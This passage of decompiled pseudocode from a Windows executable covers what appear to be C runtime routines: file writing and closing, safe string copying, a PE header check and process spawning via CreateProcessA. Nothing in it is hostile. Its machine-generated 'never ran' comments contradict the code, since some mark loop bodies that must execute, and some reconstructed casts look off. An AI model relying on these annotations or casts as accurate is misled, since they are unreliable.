              v62++;
            }
            v65 = v62 - ((int)var_1B14 + 0x58);
            *(__int64 *)((int)var_1B14 + 0x18) = (unsigned __int64)((unsigned int)var_1B14 + 0x38);
            *(int *)((int)var_1B14 + 0x14) = v65;
            *(int *)((int)var_1B14 + 0x10) = (int)var_1B14 + 0x58;
            v66 = *(int *)(v3 + *(int *)*(int *)((int)var_1B14 + 0x34));
            *(int *)((int)var_1B14 + 0xc) = v66;
            v67 = WriteFile(v66,(int)var_1B14 + 0x58, v65,*(int *)((int)var_1B14 + 0x18),*(int *)((int)var_1B14 + 0x1c));
            if (v67 == 0) {
              break;
            }
            v68 = *(int *)((int)var_1B14 + 0x38);
            *(int *)((int)var_1B14 + 0x48) += v68;
            if (v68 < v65) {
              goto LABEL_405783;
            }
            if (v60 - *(_DWORD *)((int)var_1B14 + 0x44) >= a3) {
              goto LABEL_405783;
            }
          }
        }
      }
LABEL_405777:
      error_code2 = GetLastError();
      *(int *)((int)var_1B14 + 0x54) = error_code2;
LABEL_405783:
      v70 = *(int *)((int)var_1B14 + 0x48);
      if (v70 != 0) {
        v71 = v70 - *(int *)((int)var_1B14 + 0x40);
        return v71;
      }
      v72 = *(int *)((int)var_1B14 + 0x54);
      if (v72 == 0) {
        if ((unsigned __int8)(*(_BYTE *)(v3 + *(int *)*(int *)((int)var_1B14 + 0x34) + 4) & 0x40) != 0 && *(_BYTE *)*(int *)((int)var_1B14 + 0x44) == 26) {
          v71 = 0;
          return v71;
        }
        v73 = sub_402f63();
        *(int *)v73 = 28;
        v74 = sub_402f76();
        *(int *)v74 = 0;
      }
      else {
        *(int *)((int)var_1B14 + 0x1c) = 5;
        if (v72 != 5) {
          *(int *)((int)var_1B14 + 0x1c) = v72;
          sub_402f89(v72);
        }
        else {
          v75 = sub_402f63();
          *(int *)v75 = 9;
          v76 = sub_402f76();
          *(int *)v76 = 5;
        }
      }
    }
    v71 = -1;
    return v71;
  }
  v77 = sub_402f76();
  *(int *)v77 = 0;
  v78 = sub_402f63();
  *(int *)v78 = 22;
  sub_403248();
  return -1;
}


int __cdecl sub_405813(int a1, int a2, int a3)
{
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;
  int v6;
  int v7;
  int v8;
  int v9;

  // right only while nothing it calls raises an exception: what it does then is not written
  if (a1 != -2) {
    // never ran
    if (a1 >= 0 && (*(_DWORD *)&dword_51a1f4) > (unsigned int)a1) {
      v1 = (a1 >> 5) * 4 + (int)&dword_51a200;
      v2 = (a1 & 0x1f) << 6;
      if ((unsigned __int8)(*(_BYTE *)(*(int *)v1 + v2 + 4) & 1) != 0) {
        sub_40b06b(a1);
        if ((unsigned __int8)(*(_BYTE *)(*(int *)v1 + v2 + 4) & 1) == 0) {
          v3 = sub_402f63();
          *(int *)v3 = 9;
          v4 = sub_402f76();
          *(int *)v4 = 0;
          v5 = -1;
        }
        else {
          v5 = sub_405116(a1, a2, a3);
        }
        sub_4058df(a1);
        return v5;
      }
    }
    v6 = sub_402f76();
    *(int *)v6 = 0;
    v7 = sub_402f63();
    *(int *)v7 = 9;
    sub_403248();
  }
  else {
    // never ran
    v8 = sub_402f76();
    *(int *)v8 = 0;
    v9 = sub_402f63();
    *(int *)v9 = 9;
  }
  return -1;
}


int __cdecl sub_4058df(int a1)
{

  return sub_40b10a(a1);
}


int __cdecl sub_4058e7(int a1)
{
  int v1;

  if (a1 != 0) {
    // never ran
    return *(int *)(a1 + 16);
  }
  v1 = sub_402f63();
  *(int *)v1 = 22;
  sub_403248();
  return -1;
}


int __cdecl sub_40590d(int a1)
{
  unsigned int v1;
  int v2;
  int v3;
  int v4;
  int v5;
  int v6;
  unsigned int v7;

  v1 = *(_DWORD *)(a1 + 12);
  if ((unsigned __int8)(v1 & 3) != 2 || (v1 & 0x108) == 0) {
    // never ran
    v2 = 0;
  }
  else {
    // never ran
    v3 = *(int *)(a1 + 8);
    v4 = *(int *)a1 - v3;
    if (v4 < 1) {
      v2 = 0;
    }
    else {
      v5 = sub_4058e7(a1);
      v6 = sub_405813(v5, v3, v4);
      if (v6 != v4) {
        *(int *)(a1 + 12) |= 32;
        v2 = -1;
      }
      else {
        v7 = *(_DWORD *)(a1 + 12);
        if ((char)v7 <= -1) {
          *(int *)(a1 + 12) = v7 & 0xfffffffdU;
        }
        v2 = 0;
      }
    }
  }
  *(__int64 *)a1 = *(_DWORD *)(a1 + 8);
  return v2;
}


__int64 __stdcall sub_406980(unsigned int a1, unsigned int a2, unsigned int a3, int a4)
{
  int v1;
  unsigned int v2;
  unsigned int v3;
  unsigned int v4;
  unsigned int v5;
  int v6;
  unsigned int v7;
  unsigned int v8;
  unsigned int v9;
  int v10;
  unsigned int v11;
  unsigned __int64 v12;
  unsigned __int64 v13;
  unsigned int v14;
  int v15;
  unsigned int v16;
  int v17;

  if ((int)a2 > -1) {
    // never ran
    v1 = 0;
  }
  else {
    // never ran
    a2 = -a2 - (unsigned int)(a1 != 0);
    a1 = -a1;
    v1 = 1;
  }
  if (a4 <= -1) {
    // never ran
    a4 = -a4 - (unsigned int)(a3 != 0);
    a3 = -a3;
  }
  if (a4 != 0) {
    // never ran
    v2 = a4;
    v3 = a3;
    v4 = a2;
    v5 = a1;
    while (true) {
      v6 = (int)(v2 >> 1);
      if (v6 == 0) {
        break;
      }
      v3 = v3 >> 1 | v2 << 31;
      v2 = v6;
      v5 = v5 >> 1 | v4 << 31;
      v4 >>= 1;
    }
    v7 = (unsigned int)(((unsigned __int64)(v5 >> 1) | (unsigned __int64)v4 << 31) / (unsigned __int64)(v3 >> 1 | v2 << 31));
    v8 = v7 * (unsigned int)a4;
    v9 = v7 * a3;
    v10 = (int)((unsigned __int64)v7 * (unsigned __int64)a3 >> 32);
    v11 = (unsigned int)v10 + v8;
    if (v11 < v8 || (a2 < v11 || a2 <= v11 && a1 < v9)) {
      v12 = (unsigned __int64)(v5 >> 1);
      v13 = (unsigned __int64)(v3 >> 1 | v2 << 31);
      v14 = (unsigned int)((v12 | (unsigned __int64)v4 << 31) / v13);
      v15 = (int)((unsigned __int64)v14 * (unsigned __int64)a3 >> 32);
      v11 = (unsigned int)v15 + v14 * (unsigned int)a4 - (unsigned int)a4 - (unsigned int)((unsigned int)((v12 | (unsigned __int64)v4 << 31) / v13) * a3 < a3);
      v9 -= a3;
    }
    v16 = v9 - a1;
    v17 = (int)v11 - (int)a2 - (v9 < a1);
    if (v1 - 1 > -1) {
      return CONCAT44((unsigned int)v17, v16);
    }
  }
  else {
    // never ran
    v16 = (unsigned int)(CONCAT44(a2 % a3, a1) % (unsigned __int64)a3);
    if (v1 - 1 <= -1) {
      return v16;
    }
    v17 = 0;
  }
  return CONCAT44(-(unsigned int)v17 - (unsigned int)(v16 != 0),-v16);
}


int __cdecl sub_406a69(int a1)
{
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;
  int v6;
  int error_code;

  v1 = sub_40b002(a1);
  if (v1 != -1) {
    // never ran
    v2 = *(int *)&dword_51a200;
    if (a1 == 1 && (unsigned __int8)(*(_BYTE *)(v2 + 132) & 1) != 0 || a1 == 2 && (unsigned __int8)(*(_BYTE *)(v2 + 68) & 1) != 0) {
      v3 = sub_40b002(2);
      v4 = sub_40b002(1);
      if (v4 == v3) {
        goto LABEL_406acf;
      }
    }
    v5 = sub_40b002(a1);
    v6 = CloseHandle(v5);
    if (v6 == 0) {
      error_code = GetLastError();
      goto LABEL_406ad1;
    }
  }
LABEL_406acf:
  error_code = 0;
LABEL_406ad1:
  sub_40af7c(a1);
  *(_BYTE *)(*(int *)((a1 >> 5) * 4 + (int)&dword_51a200) + ((a1 & 0x1f) << 6) + 4) = 0;
  if (error_code == 0) {
    // never ran
    return 0;
  }
  sub_402f89(error_code);
  return -1;
}


int __cdecl sub_406b05(int a1)
{
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;
  int v6;
  int v7;
  int v8;

  // right only while nothing it calls raises an exception: what it does then is not written
  if (a1 != -2) {
    // never ran
    if (a1 >= 0 && (*(_DWORD *)&dword_51a1f4) > (unsigned int)a1) {
      v1 = (a1 >> 5) * 4 + (int)&dword_51a200;
      v2 = (a1 & 0x1f) << 6;
      if ((unsigned __int8)(*(_BYTE *)(*(int *)v1 + v2 + 4) & 1) != 0) {
        sub_40b06b(a1);
        if ((unsigned __int8)(*(_BYTE *)(*(int *)v1 + v2 + 4) & 1) == 0) {
          v3 = sub_402f63();
          *(int *)v3 = 9;
          v4 = -1;
        }
        else {
          v4 = sub_406a69(a1);
        }
        sub_406bc1(a1);
        return v4;
      }
    }
    v5 = sub_402f76();
    *(int *)v5 = 0;
    v6 = sub_402f63();
    *(int *)v6 = 9;
    sub_403248();
  }
  else {
    // never ran
    v7 = sub_402f76();
    *(int *)v7 = 0;
    v8 = sub_402f63();
    *(int *)v8 = 9;
  }
  return -1;
}


int __cdecl sub_406bc1(int a1)
{

  return sub_40b10a(a1);
}


int __cdecl sub_406bc9(int a1)
{
  unsigned int v1;

  v1 = *(_DWORD *)(a1 + 12);
  if ((unsigned __int8)(v1 & 0x83) == 0 || (v1 & 8) == 0) {
    // never ran
    return v1;
  }
  sub_403258(*(int *)(a1 + 8));
  *(int *)(a1 + 12) &= 0xfffffbf7U;
  *(int *)a1 = 0;
  *(int *)(a1 + 8) = 0;
  *(int *)(a1 + 4) = 0;
  return 0;
}


int __fastcall sub_406c68(int a1, int a2, int a3, int a4)
{

  *(int *)a1 = (int)&off_40ed1c;
  *(int *)(a1 + 4) = *(int *)a3;
  *(_BYTE *)(a1 + 8) = 0;
  return a1;
}


void __fastcall sub_406c92(int a1, int a2, int a3)
{
  int v1;
  int v2;
  int v3;

  if (a3 == 0) {
    // never ran
    return;
  }
  v1 = sub_4081d0(a3);
  v2 = v1 + 1;
  v3 = sub_401c2b(v2);
  *(int *)(a1 + 4) = v3;
  if (v3 != 0) {
    // never ran
    sub_408f21(v3, v2, a3);
    *(_BYTE *)(a1 + 8) = 1;
  }
  return;
}


void __fastcall sub_406cd2(int a1)
{

  if (*(_BYTE *)(a1 + 8) != 0) {
    // never ran
    sub_403258(*(int *)(a1 + 4));
  }
  *(int *)(a1 + 4) = 0;
  *(_BYTE *)(a1 + 8) = 0;
  return;
}


int __fastcall sub_406cf0(int a1, int a2, int a3)
{

  if (a1 == a3) {
    // never ran
    return a1;
  }
  sub_406cd2(a1);
  if (*(_BYTE *)(a3 + 8) == 0) {
    // never ran
    *(int *)(a1 + 4) = *(int *)(a3 + 4);
    return a1;
  }
  sub_406c92(a1, 0,*(int *)(a3 + 4));
  return a1;
}


int __fastcall sub_406d57(int a1, int a2, int a3)
{

  *(int *)(a1 + 4) = 0;
  *(int *)a1 = (int)&off_40ed1c;
  *(_BYTE *)(a1 + 8) = 0;
  sub_406cf0(a1, 0, a3);
  return a1;
}


int __stdcall sub_406ee7(int a1, int a2)
{
  int var_24 [8];

  rep_movsd(var_24,(int)&byte_40ed40, 32);
  var_24[6] = a1;
  var_24[7] = a2;
  if (a2 != 0 && (unsigned __int8)(*(_BYTE *)a2 & 8) != 0) {
    // never ran
    var_24[5] = 0x1994000;
  }
  return RaiseException(var_24[0], var_24[1], var_24[4],(int)var_24 + 0x14);
}


void __cdecl sub_407c35(void)
{

  dword_51a1f0 = 0;
  return;
}


int __cdecl sub_407cf5(int a1)
{
  int v1;
  int v2;
  unsigned __int8 v3;
  int v4;
  int v5;
  int v6;

  // right only while nothing it calls raises an exception: what it does then is not written
  if (dword_519e00 == 0) {
    // never ran
    sub_402eca();
    sub_402d1b(30);
    sub_402a35(255);
  }
  v1 = a1 * 8 + (int)&dword_412570;
  if (*(int *)v1 != 0) {
    // never ran
    return 1;
  }
  v2 = sub_408789(24);
  if (v2 != 0) {
    // never ran
    sub_407db7(10);
    if (*(int *)v1 != 0) {
      sub_403258(v2);
      v3 = 1;
    }
    else {
      v4 = InitializeCriticalSectionAndSpinCount(v2, 4000);
      if (v4 != 0) {
        *(int *)v1 = v2;
        v3 = 1;
      }
      else {
        sub_403258(v2);
        v5 = sub_402f63();
        *(int *)v5 = 12;
        v3 = 0;
      }
    }
    sub_407dae();
    return v3;
  }
  v6 = sub_402f63();
  *(int *)v6 = 12;
  return 0;
}


int __cdecl sub_407dae(void)
{

  return sub_407cde(10);
}


int __cdecl sub_408080(int a1)
{
  int v1;

  if (*(_WORD *)a1 != 23117) {
    // never ran
    return 0;
  }
  v1 = *(int *)(a1 + 60) + a1;
  if (*(int *)v1 != 17744) {
    // never ran
    return 0;
  }
  return *(_WORD *)(v1 + 24) == 267;
}


__int64 __cdecl sub_4080c0(int a1, unsigned int a2)
{
  int v1;
  int v2;
  unsigned __int16 v3;
  unsigned int count;
  int v5;
  unsigned int index;
  int v7;
  unsigned int v8;

  v1 = *(int *)(a1 + 60);
  v2 = v1 + a1;
  v3 = *(_WORD *)(v2 + 20);
  count = *(_WORD *)(v2 + 6);
  v5 = v3 + v1 + a1;
  for (index = 0; index < count; index++) {
    // never ran
    v7 = v5 + (int)index * 40;
    v8 = *(_DWORD *)(v7 + 36);
    if (a2 >= v8 && *(_DWORD *)(v7 + 32) + v8 > a2) {
      return CONCAT44(index,(unsigned int)v7 + 24);
    }
  }
  return CONCAT44(index, 0);
}


int __cdecl sub_408110(int a1)
{
  int v1;
  __int64 v2;

  // right only while nothing it calls raises an exception: what it does then is not written
  v1 = sub_408080(4194304);
  if (v1 == 0) {
    // never ran
    return 0;
  }
  v2 = sub_4080c0(4194304, a1 - 4194304);
  if ((int)v2 == 0) {
    // never ran
    return 0;
  }
  return *(int *)((int)v2 + 36) > -1;
}


int __cdecl sub_4083c7(int a1, int a2, int a3)
{
  int v1;
  int v2;
  unsigned __int16 v3;
  int v4;
  unsigned __int8 v5;
  int v6;

  if (a1 != 0 && a2 != 0) {
    // never ran
    if (a3 != 0) {
      for (v1 = a1; a2 != 0 && *(_WORD *)v1 != 0; v1 += 2) {
        a2--;
      }
      if (a2 != 0) {
        v2 = v1 - a3;
        while (a2 != 0) {
          v3 = *(_WORD *)a3;
          *(_WORD *)(v2 + a3) = v3;
          if (v3 == 0) {
            break;
          }
          a3 += 2;
          a2--;
        }
        if (a2 != 0) {
          return 0;
        }
        *(_WORD *)a1 = 0;
        v4 = sub_402f63();
        *(int *)v4 = 34;
        v5 = 34;
        sub_403248();
        return v5;
      }
    }
    *(_WORD *)a1 = 0;
  }
  v6 = sub_402f63();
  *(int *)v6 = 22;
  v5 = 22;
  sub_403248();
  return v5;
}


int __cdecl sub_40843c(int a1, int a2, int a3, int a4)
{
  int v1;
  int v2;
  int v3;
  unsigned __int16 v4;
  int v5;
  unsigned __int16 v6;
  int v7;
  unsigned __int8 v8;
  int v9;

  if (a4 != 0) {
    // never ran
    if (a1 == 0) {
      goto LABEL_408469;
    }
  }
  else {
    // never ran
    if (a1 == 0) {
      if (a2 != a1) {
        goto LABEL_408469;
      }
      return 0;
    }
  }
  if (a2 != 0) {
    // never ran
    if (a4 == 0) {
      *(_WORD *)a1 = 0;
      return 0;
    }
    if (a3 != 0) {
      if (a4 != -1) {
        v1 = a3 - a1;
        v2 = a1;
        v3 = a2;
        while (true) {
          v4 = *(_WORD *)(v1 + v2);
          *(_WORD *)v2 = v4;
          v2 += 2;
          if (v4 == 0) {
            break;
          }
          v3--;
          if (v3 == 0) {
            goto LABEL_4084cd;
          }
          a4--;
          if (a4 == 0) {
            goto LABEL_4084cd;
          }
        }
LABEL_4084cd:
        if (a4 == 0) {
          *(_WORD *)v2 = 0;
        }
      }
      else {
        v5 = a1 - a3;
        for (v3 = a2; v3 != 0; v3--) {
          v6 = *(_WORD *)a3;
          *(_WORD *)(v5 + a3) = v6;
          if (v6 == 0) {
            break;
          }
          a3 += 2;
        }
      }
      if (v3 != 0) {
        return 0;
      }
      if (a4 != -1) {
        *(_WORD *)a1 = 0;
        v7 = sub_402f63();
        *(int *)v7 = 34;
        v8 = 34;
        sub_403248();
        return v8;
      }
      *(_WORD *)(a1 + a2 * 2 - 2) = 0;
      return 80;
    }
    *(_WORD *)a1 = 0;
  }
LABEL_408469:
  v9 = sub_402f63();
  *(int *)v9 = 22;
  v8 = 22;
  sub_403248();
  return v8;
}


int __cdecl sub_408509(int a1)
{
  int v1;

  v1 = a1;
  while (*(_WORD *)v1 != 0) {
    // never ran
    v1 += 2;
  }
  return (v1 + 2 - a1 >> 1) - 1;
}


int __cdecl sub_408524(int a1, int a2, int a3)
{
  int v1;
  unsigned __int16 v2;
  int v3;
  unsigned __int8 v4;
  int v5;

  if (a1 != 0 && a2 != 0) {
    // never ran
    if (a3 != 0) {
      v1 = a1 - a3;
      while (a2 != 0) {
        v2 = *(_WORD *)a3;
        *(_WORD *)(v1 + a3) = v2;
        if (v2 == 0) {
          break;
        }
        a3 += 2;
        a2--;
      }
      if (a2 != 0) {
        return 0;
      }
      *(_WORD *)a1 = 0;
      v3 = sub_402f63();
      *(int *)v3 = 34;
      v4 = 34;
      sub_403248();
      return v4;
    }
    *(_WORD *)a1 = 0;
  }
  v5 = sub_402f63();
  *(int *)v5 = 22;
  v4 = 22;
  sub_403248();
  return v4;
}


int __cdecl sub_408587(int a1)
{
  int v1;
  int v2;

  if (a1 >= 0) {
    // never ran
    if (a1 < 3) {
      v1 = dword_51947c;
      dword_51947c = a1;
      return v1;
    }
    if (a1 == 3) {
      return dword_51947c;
    }
  }
  v2 = sub_402f63();
  *(int *)v2 = 22;
  sub_403248();
  return -1;
}


int __cdecl sub_4085c6(int a1, int a2, int a3)
{
  int v1;
  int v2;
  unsigned __int8 v3;
  int v4;
  unsigned __int8 v5;
  int v6;

  if (a1 != 0 && a2 != 0) {
    // never ran
    if (a3 != 0) {
      for (v1 = a1; a2 != 0 && *(_BYTE *)v1 != 0; v1++) {
        a2--;
      }
      if (a2 != 0) {
        v2 = v1 - a3;
        while (a2 != 0) {
          v3 = *(_BYTE *)a3;
          *(_BYTE *)(v2 + a3) = v3;
          if (v3 == 0) {
            break;
          }
          a3++;
          a2--;
        }
        if (a2 != 0) {
          return 0;
        }
        *(_BYTE *)a1 = 0;
        v4 = sub_402f63();
        *(int *)v4 = 34;
        v5 = 34;
        sub_403248();
        return v5;
      }
    }
    *(_BYTE *)a1 = 0;
  }
  v6 = sub_402f63();
  *(int *)v6 = 22;
  v5 = 22;
  sub_403248();
  return v5;
}


int __cdecl sub_408633(int a1, int a2, int a3)
{
  typedef struct {
    unsigned __int8 unknown_0[4];
    int f_4;
    int f_8;
    unsigned __int8 f_c;
  } LocalFrame;
  int v1;
  int v2;
  unsigned __int8 v3;
  unsigned __int8 v4;
  int v5;
  unsigned __int8 v6;
  int v7;
  int v8;
  int v9;
  int v10;
  LocalFrame frame;

  sub_403bbb(&frame, 0, a3);
  if (a1 != 0) {
    // never ran
    v1 = frame.f_4;
    if (*(int *)(v1 + 8) != 0) {
      v2 = 0;
      do {
        if ((unsigned __int8)(*(_BYTE *)((unsigned int)*(_BYTE *)a1 + v1 + 29) & 4) == 0) {
          v3 = *(_BYTE *)a1;
          v4 = a2 == (unsigned int)v3;
          v5 = a1;
        }
        else {
          v6 = *(_BYTE *)a1;
          v5 = a1 + 1;
          v3 = *(_BYTE *)v5;
          if (v3 != 0) {
            if (a2 != ((unsigned int)v6 << 8 | (unsigned int)v3)) {
              goto LABEL_4086c5;
            }
            v2 = a1;
            goto LABEL_4086c5;
          }
          v4 = v2 == 0;
        }
        if (v4 != 0) {
          v2 = v5;
        }
LABEL_4086c5:
        a1 = v5 + 1;
      } while (v3 != 0);
      if (frame.f_c != 0) {
        v7 = frame.f_8 + 112;
        *(int *)v7 &= 0xfffffffdU;
      }
    }
    else {
      v2 = sub_40b8a0();
      if (frame.f_c != 0) {
        v8 = frame.f_8 + 112;
        *(int *)v8 &= 0xfffffffdU;
      }
    }
    return v2;
  }
  v9 = sub_402f63();
  *(int *)v9 = 22;
  sub_403248();
  if (frame.f_c != 0) {
    // never ran
    v10 = frame.f_8 + 112;
    *(int *)v10 &= 0xfffffffdU;
  }
  return 0;
}


int __cdecl sub_4086dd(int a1, int a2)
{

  return sub_408633(a1, a2, 0);
}


int __cdecl sub_4086f4(int a1, int a2, int a3)
{
  int v1;
  int v2;
  unsigned __int8 v3;
  unsigned __int8 v4;
  int v5;
  unsigned int v6;
  int v7;

  while (*(_BYTE *)a1 == ';') {
    // never ran
    a1++;
  }
  v1 = a3 - 1;
  if (v1 != 0) {
    // never ran
    v2 = a1;
    while (*(_BYTE *)v2 != 0) {
      v3 = *(_BYTE *)v2;
      if (v3 == ';') {
        goto LABEL_408771;
      }
      if (v3 == '"') {
        v2++;
        if (*(_BYTE *)v2 == 0) {
          goto LABEL_408772;
        }
        while (*(_BYTE *)v2 != 0) {
          v4 = *(_BYTE *)v2;
          if (v4 == '"') {
            break;
          }
          *(_BYTE *)a2 = v4;
          a2++;
          v2++;
          v1--;
          if (v1 == 0) {
            goto LABEL_40873d;
          }
        }
        if (*(_BYTE *)v2 == 0) {
          goto LABEL_408772;
        }
        v2++;
      }
      else {
        *(_BYTE *)a2 = v3;
        a2++;
        v2++;
        v1--;
        if (v1 == 0) {
          goto LABEL_40873d;
        }
      }
      continue;
LABEL_40873d:
      v5 = sub_402f63();
      *(int *)v5 = 34;
      v6 = v2;
      goto LABEL_408776;
    }
LABEL_408772:
    if (*(_BYTE *)v2 != ';') {
      v6 = v2;
      v2 = a1;
      goto LABEL_408776;
    }
LABEL_408771:
    v2++;
    goto LABEL_408772;
LABEL_408776:
    a1 = v2;
  }
  else {
    // never ran
    v7 = sub_402f63();
    *(int *)v7 = 34;
    v6 = a1;
  }
  *(_BYTE *)a2 = 0;
  return -(unsigned int)(a1 != v6) & v6;
}


int __cdecl sub_40881a(int a1, int a2)
{
  unsigned int v1;
  int v2;

  v1 = 0;
  while (true) {
    // never ran
    v2 = sub_40b94f(a1, a2);
    if (v2 != 0 || (a2 == v2 || dword_51a174 == 0)) {
      break;
    }
    Sleep(v1);
    v1 += 1000;
    if (v1 > (unsigned int)dword_51a174) {
      return v2;
    }
    if (v1 == -1) {
      return v2;
    }
  }
  return v2;
}


int __cdecl sub_408868(int a1, int a2, int a3)
{
  unsigned int v1;
  int v2;

  v1 = 0;
  while (true) {
    // never ran
    v2 = sub_40b9fc(a1, a2, a3);
    if (v2 != 0 || (a3 == v2 || dword_51a174 == 0)) {
      break;
    }
    Sleep(v1);
    v1 += 1000;
    if (v1 > (unsigned int)dword_51a174) {
      return v2;
    }
    if (v1 == -1) {
      return v2;
    }
  }
  return v2;
}


int __cdecl sub_4088ba(int a1, int a2, int a3)
{
  typedef struct {
    unsigned __int8 unknown_0[4];
    int f_4;
    int f_8;
    unsigned __int8 f_c;
  } LocalFrame;
  int v1;
  unsigned __int8 v2;
  unsigned __int8 v3;
  int v4;
  unsigned __int8 v5;
  int v6;
  int v7;
  int v8;
  int v9;
  LocalFrame frame;

  sub_403bbb(&frame, 0, a3);
  if (a1 != 0) {
    // never ran
    v1 = frame.f_4;
    if (*(int *)(v1 + 8) != 0) {
      while (true) {
        v2 = *(_BYTE *)a1;
        if (v2 == 0) {
          break;
        }
        v3 = *(_BYTE *)a1;
        if ((unsigned __int8)(*(_BYTE *)((unsigned int)v3 + v1 + 29) & 4) == 0) {
          if (a2 == (unsigned int)v3) {
            break;
          }
          v4 = a1;
        }
        else {
          v4 = a1 + 1;
          v5 = *(_BYTE *)v4;
          if (v5 == 0) {
            goto LABEL_408958;
          }
          if (a2 == ((unsigned int)v3 << 8 | (unsigned int)v5)) {
            goto LABEL_40894a;
          }
        }
        a1 = v4 + 1;
      }
      if (a2 == (unsigned int)v2) {
        goto LABEL_40894a;
      }
LABEL_408958:
      if (frame.f_c != 0) {
        v6 = frame.f_8 + 112;
        *(int *)v6 &= 0xfffffffdU;
      }
      a1 = 0;
      return a1;
    }
    a1 = sub_403000(a1,(unsigned __int8)a2);
LABEL_40894a:
    if (frame.f_c != 0) {
      v7 = frame.f_8 + 112;
      *(int *)v7 &= 0xfffffffdU;
    }
    return a1;
  }
  v8 = sub_402f63();
  *(int *)v8 = 22;
  sub_403248();
  if (frame.f_c != 0) {
    // never ran
    v9 = frame.f_8 + 112;
    *(int *)v9 &= 0xfffffffdU;
  }
  return 0;
}


int __cdecl sub_40896a(int a1, int a2)
{

  return sub_4088ba(a1, a2, 0);
}


int __cdecl sub_408981(int a1, int a2, int a3, unsigned int a4)
{
  typedef struct {
    int f_0;
    int f_4;
    int f_8;
    int f_c;
    int f_10;
    int f_14;
    int f_18;
    int f_1c;
    int f_20;
    int f_24;
  } LocalFrame;
  typedef struct {
    int f_0;
    unsigned __int8 unknown_4[46];
    unsigned __int16 f_32;
    int f_34;
    unsigned __int8 unknown_38[12];
  } LocalFrame2;
  typedef struct {
    int f_0;
    int f_4;
    int f_8;
    int f_c;
    unsigned __int8 unknown_10[3];
    unsigned __int8 f_13;
  } LocalFrame3;
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;
  int v6;
  unsigned __int16 v7;
  int v8;
  int v9;
  int v10;
  int v11;
  int v12;
  int v13;
  unsigned __int8 v14;
  int v15;
  unsigned __int8 v16;
  int v17;
  int v18;
  int v19;
  int v20;
  int v21;
  int v22;
  int v23;
  int error_code;
  int v25;
  int v26;
  int v27;
  int v28;
  int v29;
  int v30;
  LocalFrame frame;
  LocalFrame2 frame2;
  int var_28 [4];
  LocalFrame3 frame3;

  frame3.f_8 = 0;
  frame3.f_13 = 0;
  if (a1 != 0 && a1 != 1) {
    // never ran
    if (a1 >= 2) {
      if (a1 < 4) {
        goto LABEL_4089af;
      }
      if (a1 == 4) {
        frame3.f_13 = 1;
        goto LABEL_4089af;
      }
    }
    v1 = sub_402f76();
    *(int *)v1 = 0;
    v2 = sub_402f63();
    *(int *)v2 = 22;
    sub_403248();
    return -1;
  }
LABEL_4089af:
  frame3.f_4 = a3;
  while (*(_BYTE *)a3 != 0) {
    // never ran
    while (*(_BYTE *)a3 != 0) {
      a3++;
    }
    if (*(_BYTE *)(a3 + 1) != 0) {
      *(_BYTE *)a3 = ' ';
      a3++;
    }
  }
  frame.f_24 = 68;
  *(__int64 *)((int)&frame + 0x1c) = (unsigned int)&frame2;
  sub_406850(frame.f_1c,(unsigned __int8)frame.f_20, 68);
  frame2.f_0 = 68;
  v3 = dword_51a1f4;
  if (v3 != 0) {
    // never ran
    v4 = v3 - 1;
    while (v3 != 0 && *(_BYTE *)(*(int *)((v4 >> 5) * 4 + (int)&dword_51a200) + ((v4 & 0x1f) << 6) + 4) == 0) {
      v4--;
      v3--;
    }
    if (v3 < 0) {
      v5 = sub_402f63();
      *(int *)v5 = 12;
      v6 = -1;
      return v6;
    }
  }
  if ((unsigned int)v3 <= 13105) {
    // never ran
    v7 = (unsigned __int16)(v3 * 5 + 4);
    frame2.f_32 = v7;
    v8 = v7;
    frame.f_24 = 1;
    frame.f_20 = v8;
    v9 = sub_4087ce(v8, 1);
    frame2.f_34 = v9;
    if (v9 != 0) {
      *(int *)v9 = v3;
      v10 = frame2.f_34;
      frame3.f_c = 0;
      if (v3 >= 1) {
        v11 = v10 + 4;
        v12 = v10 + v3 + 4;
        do {
          v13 = frame3.f_c;
          v14 = *(_BYTE *)(((v13 & 0x1f) << 6) + *(int *)((v13 >> 5) * 4 + (int)&dword_51a200) + 4);
          if ((unsigned __int8)(v14 & 0x10) != 0) {
            *(_BYTE *)v11 = 0;
            *(int *)v12 = -1;
          }
          else {
            v15 = ((v13 & 0x1f) << 6) + *(int *)((v13 >> 5) * 4 + (int)&dword_51a200);
            v16 = *(_BYTE *)(v15 + 4);
            *(_BYTE *)v11 = v16;
            *(int *)v12 = *(int *)v15;
          }
          v17 = frame3.f_c + 1;
          frame3.f_c = v17;
          v11++;
          v12 += 4;
        } while (v17 < v3);
        v10 = frame2.f_34;
      }
      if (frame3.f_13 != 0) {
        v18 = v10 + v3;
        v19 = 0;
        while (true) {
          if (v3 > 2) {
            frame.f_24 = 3;
            v20 = 3;
          }
          else {
            v20 = v3;
          }
          if (v20 <= v19) {
            break;
          }
          *(_BYTE *)(v10 + v19 + 4) = 0;
          *(int *)(v18 + v19 * 4 + 4) = -1;
          v19++;
        }
        frame3.f_8 = 8;
      }
      v21 = sub_402f76();
      *(int *)v21 = 0;
      frame.f_24 = (int)var_28;
      frame.f_20 = (int)&frame2;
      *(__int64 *)((int)&frame + 0x18) = a4;
      v22 = frame3.f_8;
      frame.f_14 = v22;
      frame.f_10 = 1;
      frame.f_c = 0;
      *(__int64 *)((int)&frame + 4) = (unsigned int)frame3.f_4;
      frame.f_0 = a2;
      v23 = CreateProcessA(a2, frame.f_4, frame.f_8, 0, 1, v22, frame.f_18, frame.f_1c,&frame2, var_28);
      error_code = GetLastError();
      v25 = frame2.f_34;
      frame.f_24 = v25;
      sub_403258(v25);
      if (v23 != 0) {
        if (a1 != 2) {
          v26 = (int)&frame + 0x28;
        }
        else {
          v26 = (int)&frame + 0x24;
          *(int *)v26 = 0;
          sub_402ca3();
        }
        if (a1 != 0) {
          if (a1 != 4) {
            v6 = var_28[0];
            goto LABEL_408b69;
          }
          v6 = 0;
        }
        else {
          *(int *)(v26 - 4) = -1;
          v27 = var_28[0];
          *(int *)(v26 - 8) = v27;
          WaitForSingleObject(v27,-1);
          *(int *)(v26 - 4) = (int)&frame3;
          v28 = var_28[0];
          *(int *)(v26 - 8) = v28;
          GetExitCodeProcess(v28,&frame3);
          v6 = frame3.f_0;
        }
        v29 = var_28[0];
        *(int *)(v26 - 4) = v29;
        CloseHandle(v29);
LABEL_408b69:
        v30 = var_28[1];
        *(int *)(v26 - 4) = v30;
        CloseHandle(v30);
        return v6;
      }
      frame.f_24 = error_code;
      sub_402f89(error_code);
      v6 = -1;
      return v6;
    }
  }
  v5 = sub_402f63();
